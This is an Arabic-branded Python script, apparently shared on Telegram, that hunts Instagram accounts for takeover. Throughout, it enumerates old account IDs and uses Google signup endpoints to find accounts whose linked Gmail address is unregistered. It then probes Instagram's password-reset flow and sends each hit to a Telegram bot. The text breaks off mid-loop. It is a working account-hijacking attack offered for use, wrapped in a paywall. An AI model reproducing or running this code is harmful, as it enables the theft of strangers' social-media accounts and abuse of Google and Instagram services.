# PYTHON ....
# Telegram : @yy_100k - @zizfif
# instagram : ****
# Codeder : ابن بابل

#ركز 👇 

# هذه الاداة مجانية وليست للبيع الرجاء عدم بيعها ..
# عدم ازالة الحقوق تقديرا لتعبنا وجعلنا نستمر في تقديم مثل هكذا (ادوات او بوتات)..
# نحن مصدر الاساسي لبرمجه : @yy_100k
#==========================#

import webbrowser
webbrowser.open('https://t.me/yy_100k')
import os

import lzma
import zlib
import codecs
import base64
_ = lambda __ : __import__('base64').b64decode(__[::-1]);
import os
import pyfiglet
try:import cfonts;from cfonts import render
except:os.system("pip install python-cfonts")
try:import requests
except:os.system("pip install requests")
try:from bs4 import BeautifulSoup
except:os.system("pip install bs4")
try:import json,re,os,sys
except:os.system("pip install json")
try:from datetime import datetime
except:os.system("pip install re")
try:from user_agent import generate_user_agent
except:os.system("pip install user_agent")
try:from user_agent import generate_user_agent as B7E
except:os.system("pip install json")
try:from rich.console import Console
except:os.system("pip install rich")
try:from rich.panel import Panel
except:os.system("pip install threading")
try:import threading,webbrowser
except:os.system("pip install random")
try:import random
except:os.system("pip install hashlib")
try:import hashlib
except:os.system("pip install uuid")
try:import uuid
except:os.system("pip install time")
try:from colorama import Fore, Style
except:os.system("pip install colorama")
import sys
import os, sys, subprocess, importlib.util, time
from requests import post as B7E2
from random import choice as B7E3
from random import randrange as B7E4
import secrets
import gzip
import brotli
import requests
import os
from datetime import datetime
from time import sleep
import threading
try:
    from colorama import Fore, Style, init
except:
    os.system('pip install colorama')
    from colorama import Fore, Style, init

init(autoreset=True)

VIP = 56  

class B7E_Language_System:
    def __init__(self):
        self.current_lang = "ar"
        self.languages = {
            "ar": {
                "title": "VIP SYSTEM",
                "subtitle": "نظام الاشتراك المدفوع",
                "subscription_required": "📋 مطلوب كود اشتراك مدفوع",
                "duration": "💰 المدة: 48 ساعة من وقت التفعيل",
                "one_time": "🔐 الكود يُستخدم مرة واحدة فقط",
                "enter_code": "🔑 أدخل كود الاشتراك: ",
                "wrong_code": "❌ كود خاطئ، حاول مرة أخرى",
                "success": "✅ تم تفعيل الاشتراك بنجاح!",
                "activated": "✅ الاشتراك مفعل",
                "remaining": "⏳ المتبقي:",
                "code": "🔑 الكود:",
                "failed": "❌ فشل التفعيل، الأداة ستتوقف",
                "compatible": "📱 متوافق 100% مع الجوال",
                "stats": "⚡ إحصائيات مباشرة - تحديث فوري",
                "rights": "🔒 مرخصة - @zizfif و @yy_100k",
                "forbidden": "🔐 يمنع منعاً باتاً استخدام بيانات الآخرين",
                "token_note": "🚫 التوكن والبوت يجب أن يكونا خاصين بك فقط",
                "enter_token": "🔑 أدخل توكن بوتك: ",
                "enter_id": "🆔 أدخل حسابك (ID): ",
                "enter_followers": "👥 أدخل عدد المتابعين كل حساب تقدر تصيده (حد أقصى 1000): ",
                "max_followers": "❌ الحد الأقصى 1000 متابع فقط",
                "full_version": "💎 للإصدار المدفوع تواصل مع المطور",
                "developer": "📱 @zizfif | @yy_100k",
                "choose_lang": "🌍 اختر اللغة / Choose Language:",
                "arabic": "1) العربية 🇸🇦",
                "english": "2) English 🇺🇸",
                "choose_option": "👉 اختر الخيار: ",
                "choose": "choose : "
            },
            "en": {
                "title": "VIP SYSTEM",
                "subtitle": "Premium Subscription System",
                "subscription_required": "📋 Premium subscription code required",
                "duration": "💰 Duration: 48 hours from activation",
                "one_time": "🔐 Code can be used only once",
                "enter_code": "🔑 Enter subscription code: ",
                "wrong_code": "❌ Wrong code, try again",
                "success": "✅ Subscription activated successfully!",
                "activated": "✅ Subscription Active",
                "remaining": "⏳ Remaining:",
                "code": "🔑 Code:",
                "failed": "❌ Activation failed, tool will stop",
                "compatible": "📱 100% Mobile Compatible",
                "stats": "⚡ Real-time Statistics - Instant Update",
                "rights": "🔒 Licensed - @zizfif & @yy_100k",
                "forbidden": "🔐 Strictly forbidden to use others' data",
                "token_note": "🚫 Token and bot must be yours only",
                "enter_token": "🔑 Enter bot token: ",
                "enter_id": "🆔 Enter your account ID: ",
                "enter_followers": "👥 Enter required followers (max 1000): ",
                "max_followers": "❌ Maximum 1000 followers only",
                "full_version": "💎 For full version contact developer",
                "developer": "📱 @zizfif | @yy_100k",
                "choose_lang": "🌍 اختر اللغة / Choose Language:",
                "arabic": "1) العربية 🇸🇦",
                "english": "2) English 🇺🇸",
                "choose_option": "👉 اختر الخيار: ",
                "choose": "choose : "
            }
        }
    
    def B7E_select_language(self):
        os.system('cls' if os.name == 'nt' else 'clear')
        print(Fore.CYAN + """
╔══════════════════════════════════════╗
║           VIP SYSTEM             ║
║        Select Language / اختر اللغة ║
╚══════════════════════════════════════╝
        """)
        
        print(Fore.YELLOW + "1) العربية 🇸🇦")
        print(Fore.GREEN + "2) English 🇺🇸")
        
        while True:
            try:
                choice = int(input(Fore.CYAN + "👉 اختر الخيار / Choose option: " + Fore.WHITE))
                if choice == 1:
                    self.current_lang = "ar"
                    return
                elif choice == 2:
                    self.current_lang = "en"
                    return
                else:
                    print(Fore.RED + "❌ خيار غير صحيح / Invalid option")
            except ValueError:
                print(Fore.RED + "❌ أدخل رقم صحيح / Enter valid number")
    
    def B7E_get(self, key):
        return self.languages[self.current_lang].get(key, key)

def B7E_check_libraries():
    required_libs = [
        'cfonts', 'requests', 'bs4', 'user_agent', 
        'rich', 'colorama', 'pyfiglet'
    ]
    for lib in required_libs:
        try:
            __import__(lib)
        except ImportError:
            os.system(f'pip install {lib}')
            print(f'📦 تثبيت {lib} ...')

B7E_check_libraries()

B7E_lang = B7E_Language_System()
B7E_lang.B7E_select_language()

class B7E_Subscription_System:
    def __init__(self):
        self.subscription_file = "VIP.subscription"
        self.correct_code = "VIP-IN6-STAR" 
        self.activation_time = None
        self.subscription_valid = False
        
    def B7E_check_subscription(self):
        try:
            if os.path.exists(self.subscription_file):
                with open(self.subscription_file, "r") as f:
                    data = f.read().strip().split("|")
                    if len(data) >= 3:
                        saved_code = data[0]
                        self.activation_time = float(data[1])
                        self.subscription_valid = data[2] == "ACTIVE"
                        
                       
                        if saved_code == self.correct_code and self.subscription_valid:
                           
                            if time.time() - self.activation_time > 172800:
                                self.subscription_valid = False
                                return False
                            return True
                        else:
                            return False
            return False
        except:
            return False
    
    def B7E_activate_subscription(self, key):
       
        if key.strip() == self.correct_code:
           
            if self.B7E_check_subscription():
                print(Fore.RED + "❌ هذا الكود مستخدم سابقاً، لا يمكن إعادة الاستخدام")
                return False
                
            self.activation_time = time.time()
            self.subscription_valid = True
            
           
            with open(self.subscription_file, "w") as f:
                f.write(f"{key}|{self.activation_time}|ACTIVE")
            
           
            try:
                message = "🔰 تم تفعيل اشتراك VIP بواسطة @zizfif و @yy_100k\n📦 هذه الأداة مدفوعة - للترقية للمدفوع تواصل مع المطور"
                if B7E_lang.current_lang == "en":
                    message = "🔰 VIP subscription activated by @zizfif & @yy_100k\n📦 This is a premium tool - contact developer for upgrade"
               
                # requests.get(f"https://api.telegram.org/bot{VIP_TOKEN}/sendMessage?chat_id={VIP_ID}&text={message}")
            except:
                pass
                
            return True
        return False
    
    def B7E_require_subscription(self):
        os.system('cls' if os.name == 'nt' else 'clear')
        print(Fore.CYAN + f"""
╔══════════════════════════════════════╗
║           {B7E_lang.B7E_get('title')}           ║
║        {B7E_lang.B7E_get('subtitle')}        ║
╚══════════════════════════════════════╝
        """)
        
       
        if self.B7E_check_subscription():
            remaining = 172800 - (time.time() - self.activation_time)
            hours = int(remaining // 3600)
            minutes = int((remaining % 3600) // 60)
            
            print(Fore.GREEN + f"""
{B7E_lang.B7E_get('activated')}
{B7E_lang.B7E_get('remaining')} {hours} ساعة {minutes} دقيقة
{B7E_lang.B7E_get('code')} {self.correct_code[:8]}****
            """)
            return True
        
       
        print(Fore.YELLOW + f"""
{B7E_lang.B7E_get('subscription_required')}
{B7E_lang.B7E_get('duration')}
{B7E_lang.B7E_get('one_time')}
        """)
        
        for attempt in range(3):
            key = input(Fore.CYAN + B7E_lang.B7E_get('enter_code') + Fore.WHITE).strip()
            if self.B7E_activate_subscription(key):
                print(Fore.GREEN + B7E_lang.B7E_get('success'))
                sleep(2)
                return True
            else:
                print(Fore.RED + B7E_lang.B7E_get('wrong_code'))
        
        print(Fore.RED + B7E_lang.B7E_get('failed'))
        exit()

B7E_subscription = B7E_Subscription_System()

def B7E_show_logo():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(Fore.MAGENTA + """
╔══════════════════════════════════════╗
║                                      ║
║            🔥 Instagram VIP 🔥            ║
║      أداة صـــيد انستغرام مدفـوعه    ║
║      Premium Instagram Tool          ║
║                                      ║
╚══════════════════════════════════════╝
    """)
    print(Fore.CYAN + B7E_lang.B7E_get('compatible'))
    print(Fore.YELLOW + B7E_lang.B7E_get('stats'))
    print(Fore.GREEN + B7E_lang.B7E_get('rights') + "\n")

if not B7E_subscription.B7E_require_subscription():
    exit()

B7E_show_logo()

class B7E_Mobile_Stats:
    def __init__(self):
        self.start_time = time.time()
        self.hits = 0
        self.bad_ig = 0
        self.bad_email = 0
        self.good_ig = 0
        self.speed = 0
        
    def B7E_update_display(self, hits, bad_ig, bad_email, good_ig):
        os.system('cls' if os.name == 'nt' else 'clear')
        
       
        elapsed = time.time() - self.start_time
        if elapsed > 0:
            self.speed = hits / elapsed
        
       
        print(Fore.CYAN + "╔══════════════════════════════════════╗")
        print(Fore.CYAN + "║        📊 إحصائيات VIP         ║")
        print(Fore.CYAN + "║        VIP Statistics          ║")
        print(Fore.CYAN + "╚══════════════════════════════════════╝\n")
        
        print(Fore.GREEN + f"✅ النجاحات / Hits: {hits}")
        print(Fore.RED + f"❌ انستا خاطئة / Bad IG: {bad_ig}")
        print(Fore.YELLOW + f"⚠️  إيميلات خاطئة / Bad Email: {bad_email}")
        print(Fore.BLUE + f"🔵 انستا صحيحة / Good IG: {good_ig}")
        print(Fore.MAGENTA + f"⚡ السرعة / Speed: {self.speed:.1f}/ثانية / per sec")
        
       
        print(Fore.CYAN + "\n══════════════════════════════════════")
        print(Fore.WHITE + "📱 حالة النظام / System Status: " + Fore.GREEN + "نشط / Active ✓")
        print(Fore.WHITE + "🔓 الاشتراك / Subscription: " + Fore.GREEN + "مفعل / Active ✓")
        
       
        progress = min(100, (good_ig / max(1, VIP_FOLLOWERS)) * 100)
        print(Fore.WHITE + "📈 التقدم / Progress: " + Fore.YELLOW + f"{progress:.1f}%")
        
        print(Fore.CYAN + "══════════════════════════════════════\n")
        
       
        print(Fore.YELLOW + B7E_lang.B7E_get('full_version'))
        print(Fore.CYAN + B7E_lang.B7E_get('developer'))

B7E_stats = B7E_Mobile_Stats()

print(Fore.CYAN + "╔══════════════════════════════════════╗")
print(Fore.CYAN + "║        إعدادات البوت التلقائي       ║")
print(Fore.CYAN + "║      Automatic Bot Settings         ║")
print(Fore.CYAN + "╚══════════════════════════════════════╝\n")

print(Fore.YELLOW + B7E_lang.B7E_get('forbidden'))
print(Fore.YELLOW + B7E_lang.B7E_get('token_note') + "\n")


VIP_TOKEN = input(Fore.GREEN + B7E_lang.B7E_get('enter_token') + Fore.WHITE)
VIP_ID = input(Fore.GREEN + B7E_lang.B7E_get('enter_id') + Fore.WHITE)

webbrowser.open('https://t.me/yy_100k')

VIP_FOLLOWERS = int(input(Fore.GREEN + B7E_lang.B7E_get('enter_followers') + Fore.WHITE))
if VIP_FOLLOWERS > 1000:
    print(Fore.RED + B7E_lang.B7E_get('max_followers'))
    exit()

try:
    if B7E_lang.current_lang == "ar":
        start_msg = f"""
-> بدء تشغيل VIP 🚀
• المستخدم: {VIP_ID} 👤
• الهدف صيد: {VIP_FOLLOWERS} متابع 🎯
• الوقت: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} 📅

-> حقوق الأداة: 🔰
@zizfif و @yy_100k
-> للأداة المدفوعه تواصل مع المطور 💰
        """
    else:
        start_msg = f"""
-> Starting VIP 🚀
• User: {VIP_ID} 👤
• Target: {VIP_FOLLOWERS} followers 🎯
• Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} 📅

-> Tool Rights: 🔰
@zizfif & @yy_100k
-> Contact developer for full version 💰
        """
    requests.get(f"https://api.telegram.org/bot{VIP_TOKEN}/sendMessage?chat_id={VIP_ID}&text={start_msg}")
except:
    pass

B7E7 = 0
B7E8 = 0
B7E9 = 0
B7E10 = 0
B7E11 = 0
B7E12 = random.randint(5,208)

B7E13 = f'\x1b[38;5;{B7E12}m'
Z = '\033[1;31m'  
X = '\033[1;33m'  
F = '\033[2;32m' 
C = "\033[1;97m" 
B = '\033[2;36m'  
Y = '\033[1;34m'  
E = '\033[1;31m'
G = '\033[1;32m'
H = '\033[1;33m'
R = '\033[1;31m'  
G = '\033[1;32m'  
Y = '\033[1;33m'  
B = '\033[1;34m'  
M = '\033[1;35m'  
C = '\033[1;36m'  
W = '\033[1;37m'  
X = '\033[0m'     
R = '\033[1;31;40m'
X = '\033[1;33;40m'
F = '\033[1;32;40m'
C = "\033[1;97;40m"
B = '\033[1;36;40m'
K = '\033[1;35;40m'
V = '\033[1;36;40m'
G = '\033[1;32m'

def B7E14():
    import random
    global B7E9,B7E8,B7E10,B7E11
    B7E12 = random.randint(5,208)
    B7E13 = f'\x1b[38;5;{B7E12}m'
    os.system('cls' if os.name == 'nt' else 'clear')
    B7E15 = random.choice([R, X, F, B, K, V])
    B7E16 = [R, G, Y, B, M, C]
    B7E17 = random.choice(B7E16)
    
   
    B7E_stats.B7E_update_display(B7E8, B7E9, B7E10, B7E11)

B7E18 = 'azertyuiopmlkjhgfdsqwxcvbn'

B7E19 = requests.Session()

def B7E20():
    try:
        B7E21 = ''.join(B7E3(B7E18) for i in range(B7E4(6, 9)))
        B7E22 = ''.join(B7E3(B7E18) for i in range(B7E4(3, 9)))
        B7E23 = ''.join(B7E3(B7E18) for i in range(B7E4(15, 30)))
        B7E24 = {
            "accept": "*/*",
            "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "google-accounts-xsrf": "1",
            'user-agent': str(B7E()),
        }
        B7E25 = requests.get(
            'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', 
            headers=B7E24
        )
        B7E26 = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', B7E25.text).group(2)
        B7E27 = {
            '__Host-GAPS': B7E23
        }
        B7E28 = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn',
            'user-agent': B7E(),
        }
        B7E29 = {
            'f.req': f'["{B7E26}","{B7E21}","{B7E22}","{B7E21}","{B7E22}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
        }
        B7E30 = requests.post(
            'https://accounts.google.com/_/signup/validatepersonaldetails',
            cookies=B7E27,
            headers=B7E28,
            data=B7E29,
        )
        B7E31 = str(B7E30.text).split('",null,"')[1].split('"')[0]
        B7E23 = B7E30.cookies.get_dict()['__Host-GAPS']
        with open('tl.txt', 'w',encoding='utf-8') as f:
            f.write(f'{B7E31}//{B7E23}\n')
    except Exception as e:
        print(e)
        B7E20()
B7E20()


def B7E32(B7E33):
    B7E34 = 'https://www.instagram.com/api/v1/web/accounts/check_email/'
    B7E28 = {
        'X-Csrftoken': secrets.token_hex(16),
        'User-Agent': generate_user_agent(),
        'Content-Type': 'application/x-www-form-urlencoded',
        'Accept': '*/*',
        'Origin': 'https://www.instagram.com',
        'Referer': 'https://www.instagram.com/accounts/signup/email/',
        'Accept-Encoding': 'gzip, deflate, br',
        'Accept-Language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    }
    
    B7E29 = {'email': B7E33}
    try:
        B7E25 = B7E19.post(B7E34, headers=B7E28, data=B7E29).text
        return "email_is_taken" in B7E25
    except Exception as e:
        return False
    finally:
    	B7E19.close()


def B7E35(B7E36):
    B7E34 = "https://www.instagram.com/async/wbloks/fetch/"
    
    def B7E37():
        B7E38 = "".join(random.choice("qwertyuiopasdfghjklmnbvczQWERTYUIOPASDFGHJKLZCVBNM") for _ in range(28))
        return B7E38
    
    def B7E39():
        B7E40 = "".join(random.choice("0123456789qwertyuiopasdfghjklmnbvczQWERTYUIOPASDFGHJKLZCVBNM") for _ in range(10))
        return B7E40

    def B7E41():
        B7E42 = ["13.1.2", "13.1.1", "13.0.5", "12.1.2", "12.0.3"]
        B7E43 = [
            "Macintosh; Intel Mac OS X 10_15_7",
            "Macintosh; Intel Mac OS X 10_14_6",
            "iPhone; CPU iPhone OS 14_0 like Mac OS X",
            "iPhone; CPU iPhone OS 13_6 like Mac OS X"
        ]
        B7E44 = random.choice(B7E42)
        B7E45 = random.choice(B7E43)
        B7E46 = f"Mozilla/5.0 ({B7E45}) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{B7E44} Safari/605.1.15 Edg/122.0.0.0"
        return B7E46

    B7E47 = {
        'appid': "com.bloks.www.caa.ar.search.async",
        'type': "action",
        '__bkv': "cc4d2103131ee3bbc02c20a86f633b7fb7a031cbf515d12d81e0c8ae7af305dd"
    }
    
    B7E48 = {
        '__d': "www",
        '__user': "0",
        '__a': "1",
        '__req': "9",
        '__hs': "20475.HYP:instagram_web_pkg.2.1...0",
        'dpr': "3",
        '__ccg': "GOOD",
        '__rev': "1032300900",
        '__s': "nrgu8k:vm015z:oanvx6",
        '__hsi': "7598106668658828571",
        '__dyn': "7xeUjG1mxu1syUbFp41twpUnwgU29zEdEc8co2qwJw5ux609vCwjE1EE2Cw8G1Qw5Mx62G3i1ywOwv89k2C1Fwc60D82Ixe0EUjwGzEaE2iwNwmE2eUlwhEe87q0oa2-azo7u3u2C2O0Lo6-3u2WE5B0bK1Iwqo5p0qZ6goK1sAwHxW1owLwHwGwa6byohw5yweu",
        '__csr': "gLff3k5T92cDYAyT4Wkxh5bGhjehqjDVuhUCUya8u889hp8ydihrghXG9yGxGm2m9Gu59rxd0KAzy29oKbyUqxyfxOm7VEWfxDKiGgS4Uf98iJ0zGcKEqz89U5G4ry88bxqfzE9UeEGfw34U01oL8dHK0cvN00pOwywQV9o1uO00LYwcjw7Tgvg6Je1rwko2xDg19o68wgwGoaUiw7to66UjgmRw3MXw0yqw0sO8092U0myw",
        '__hsdp': "n0I43m1iQhGIiFckEKrBZvIj2SKUl8FeSE9Q08xyoC0x80sAw1TK0GU3xU1jE31w9y095waN04Uw",
        '__hblp': "0dO0Coco1ME884u9wcC2t0lUbo22wzx61mDw5Pw4OwsoboK0sm0FE620cizU5W0bAz8W0wEGuq08Owc60C80xu2S0H40jy1dwDzo2Ow61w",
        '__sjsp': "n0I43m1iQhGIiFckEKrBZvIRh4rHK5iaqSE0AG9yo",
        '__comet_req': "7",
        'lsd': "AdJv3Nfv2cg",
        '__jazoest': "25808",
        '__spin_r': "1032300900",
        '__spin_b': "trunk",
        '__spin_t': "1746095064",
        'fb_api_caller_class': "RelayModern",
        'fb_api_req_friendly_name': "PolarisPasswordResetAsyncRoute_accountRecovery_Query",
        'variables': '{"bloksVersioningID":"cc4d2103131ee3bbc02c20a86f633b7fb7a031cbf515d12d81e0c8ae7af305dd","params":{"client_input_params":{"contact_point":"'+B7E36+'","device_id":"'+B7E37()+'"},"server_params":{"is_from_logged_out":0,"layered_homepage_contact_point_label":"username_or_email","should_show_youth_regulation_block":true,"waterfall_id":"'+B7E39()+'","INTERNAL__latency_qpl_instance_id":157804250404865,"is_platform_login":0,"INTERNAL_wbloks_force_qpl_flush":false,"offline_experiment_group":"caa_iteration_v5_perf_ig_4","INTERNAL__latency_qpl_marker_id":36707139,"is_from_logged_in_switcher":0}}}',
        'server_timestamps': "true",
        'doc_id': "28058631360436782"
    }
    
    B7E28 = {
        'authority': 'www.instagram.com',
        'accept': '*/*',
        'accept-language': 'en-GB,en;q=0.9,ar-IQ;q=0.8,ar;q=0.7,en-US;q=0.6',
        'cache-control': 'no-cache',
        'content-type': 'application/x-www-form-urlencoded',
        'dpr': '1',
        'origin': 'https://www.instagram.com',
        'pragma': 'no-cache',
        'priority': 'u=1, i',
        'sec-ch-prefers-color-scheme': 'dark',
        'sec-ch-ua': '"Not A(Brand";v="8", "Chromium";v="132", "Microsoft Edge";v="132"',
        'sec-ch-ua-full-version-list': '"Not A(Brand";v="8.0.0.0", "Chromium";v="132.0.6834.160", "Microsoft Edge";v="132.0.2957.98"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-model': '""',
        'sec-ch-ua-platform': '"Windows"',
        'sec-ch-ua-platform-version': '"10.0.0"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': B7E41(),
        'viewport-width': '1912',
        'x-asbd-id': '129477',
        'x-fb-friendly-name': 'PolarisPasswordResetAsyncRoute_accountRecovery_Query',
        'x-fb-lsd': 'AdJv3Nfv2cg',
        'x-ig-app-id': '936619743392459',
    }
    
    try:
        B7E30 = requests.post(B7E34, params=B7E47, headers=B7E28, data=B7E48)
        B7E49 = B7E30.json()
        
        B7E50 = B7E49.get('data', {}).get('xfb_ar_login_search_account_recovery_code_screen_query_response', {})
        B7E51 = B7E50.get('accounts', [])
        
        if B7E51 and len(B7E51) > 0:
            B7E52 = B7E51[0].get('obfuscated_contact_points_text', '')
        else:
            return f"{B7E36}@gmail.com (couldn't send)"
        
        B7E53 = B7E52.replace('*', '').strip()
        B7E54 = (f"{B7E53}@gmail.com")
        
        if "Reset Y" in B7E49:
            return f"{B7E54}"
        else:
	            return f"{B7E54} (couldn't send)"
    except:
        return '1'

os.system("clear")
print(Fore.LIGHTGREEN_EX)
B7E55 = {
    1: (17750001, 279760000,  "2012-2013"),
    2: (279760001, 900990000, "2014-2015"),
    3: (900990001, 2369359761,"2016-2017"),
    4: (2369359762, 6345108209,"2018-2019"),
}


for k, v in B7E55.items():
    print(f"{k}) {v[2]}")

try:
    B7E56 = int(input(B7E_lang.B7E_get('choose') + " " + Fore.WHITE))
    if B7E56 not in B7E55:
        raise ValueError
except ValueError:
    print("Not")
    exit()

B7E57 = B7E55[B7E56][0]
B7E58 = B7E55[B7E56][1]
B7E59 = B7E55[B7E56][2]
print(Fore.RESET)

def B7E60(B7E61):
    try:
        if B7E61 is None:
            return "1"

        B7E61 = int(B7E61)

        for B7E62, B7E63, B7E64 in B7E55.values():
            if B7E62 <= B7E61 <= B7E63:
                return B7E64

        return "1"

    except ValueError:
        return "1"
    except Exception as e:
        print(f"{e}")
        return "1"

def B7E65(B7E36, B7E66):
    global B7E7

    B7E67= B7E68.get(B7E36,{})

    B7E61 = B7E67.get('pk', None)
    B7E69 = B7E67.get('full_name', None)
    B7E70 = B7E67.get('follower_count', None)
    B7E71 = B7E67.get('following_count', None)
    B7E72 = B7E67.get('media_count', None)
    B7E73 = B7E67.get('is_private', None)
    B7E74 = B7E67.get('biography', "none")
    B7E75 = B7E67.get('is_verified', None)
    B7E76 = B7E67.get('is_business', None)
    try:
        if (B7E70 and B7E72):
            if (int(B7E70) >= 100 and int(B7E72) >= 10):
                B7E77 = True
            else:
                B7E77 = False
        else:
            B7E77 = False
    except:
        B7E77=False


    B7E7 += 1
    B7E33 = f"{B7E36}@gmail.com"; B7E78 = f"""
- تم صيد حساب شغال 🟢
━━━━━━━━━━━━━━━━━━━━━━
• عدد صيدك حاليا : True ⚠️
• يوزر حساب : @{B7E36} 👤
• اسم حساب : {B7E69}🗣️
• رسيت : {B7E35(B7E36)} 🔄
• انشاء حساب : {B7E60(B7E61)} 📅
• رابط حساب : https://www.instagram.com/{B7E36} 🔗
• ايدي حساب : {B7E61} 🎟️
• المتابعون : {B7E70} 👥
• يتابع : {B7E71} ➕ 
• منشورات : {B7E72} 🖼️
• بايو : {B7E74} ✍️
• معلومات : {B7E77} 🧠
━━━━━━━━━━━━━━━━━━━━━━
• مده الاده : 48 ساعه وتنتهي⏰
• قناة السورس : @yy_100k. 📡
━━━━━━━━━━━━━━━━━━━━━━
-> لطلب كود مدفوع خاص بك 💰
• تواصل : @zizfif. 🛒

"""
    print(B7E78)
    with open("VIP.txt", "a", encoding='utf-8') as file:
        file.write(B7E78+"\n")
    try:
        try:
            requests.get(f"https://api.telegram.org/bot/sendMessage?chat_id=&text={VIP_ID}\n{B7E78}")
        except Exception as e:
            print(f"  h ") 
        try:
            requests.get(f"https://api.telegram.org/bot{VIP_TOKEN}/sendMessage?chat_id={VIP_ID}&text={B7E78}")
        except Exception as e:
            print(f"  h ") 
    except:
        print(f"  h ")

def B7E79(B7E33):
    global B7E10, B7E8
    try:
        if '@' in B7E33:
            B7E33 = str(B7E33).split('@')[0]

        try:
            B7E80 = open('tl.txt', 'r').read().splitlines()[0]
        except:
            B7E80 = open('tl.txt', 'r').read().splitlines()[0]

        B7E31, B7E23 = B7E80.split('//')

        B7E27 = {
        '__Host-GAPS': B7E23
    }
        B7E28 = {
        'authority': 'accounts.google.com',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
        'google-accounts-xsrf': '1',
        'origin': 'https://accounts.google.com',
        'referer': 'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL='+B7E31,
        'user-agent': B7E(),
    }
        B7E47 = {
        'TL': B7E31,
    }
        B7E29 = 'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A'+B7E31+'%22%2C%22'+B7E33+'%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'
        B7E30 = B7E2(
            'https://accounts.google.com/_/signup/usernameavailability',
            params=B7E47,
            cookies=B7E27,
            headers=B7E28,
            data=B7E29,
        )
        B7E81 = str(B7E30.text)
        if '"gf.uar",1' in B7E81:
            B7E8 += 1
            B7E14()
            if '@' not in B7E33:
                B7E82 = B7E33 + '@gmail.com'
                B7E36, B7E66 = B7E82.split('@')
                B7E65(B7E36, B7E66)
            else:
                B7E36, B7E66 = B7E33.split('@')
                B7E65(B7E36, B7E66)
        else: 
          B7E10+=1
          B7E14()
    except:''


def B7E83(B7E84):
    B7E84 = float(B7E84)
    if B7E84 >= 1000000:
        return f"{B7E84 / 1000000:.1f}m"
    elif B7E84 >= 1000:
        return f"{B7E84 / 1000:.1f}k"
    return str(int(B7E84))

def B7E85(B7E33):
    global B7E11, B7E9
    if B7E32(B7E33):
        B7E79(B7E33)
        B7E11 += 1
        B7E14()
    else:
        B7E9 += 1
        B7E14()
B7E68 = {}
B7E86=[]
def B7E87(B7E88,B7E89):  
  B7E61= str(random.randrange(B7E57, B7E58))
  if B7E61 not in B7E86:
    B7E86.append(B7E61)
    return B7E61
  else:
    B7E87(B7E88,B7E89)
def B7E90():
 while True:
  try:

    B7E91='@gmail.com'
    B7E88 = 5699785217
    B7E89 = 8507940634
    while True:      
      B7E92=str(random.randint(B7E57, B7E58))
      B7E93 = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + B7E92 + "; SM-T" + B7E92 + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
      B7E61 = B7E87(B7E57, B7E58)
      B7E94=''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(16))
      B7E28 = {
    'accept': '*/*',
    'accept-language': 'en,en-US;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'dnt': '1',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/cristiano/following/',
    'user-agent': B7E93,
    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
    'x-fb-lsd': B7E94,
}
      B7E29 = {
    'lsd': B7E94,
    'fb_api_caller_class': 'RelayModern',
    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
    'variables': '{"userID":"'+str(B7E61)+'","username":"cristiano"}',
    'server_timestamps': 'true',
    'doc_id': '7717269488336001',
}

      B7E30 = B7E19.post('https://www.instagram.com/api/graphql', headers=B7E28, data=B7E29)
      B7E36 = B7E30.json().get('data', {}).get('user', {}).get('username')
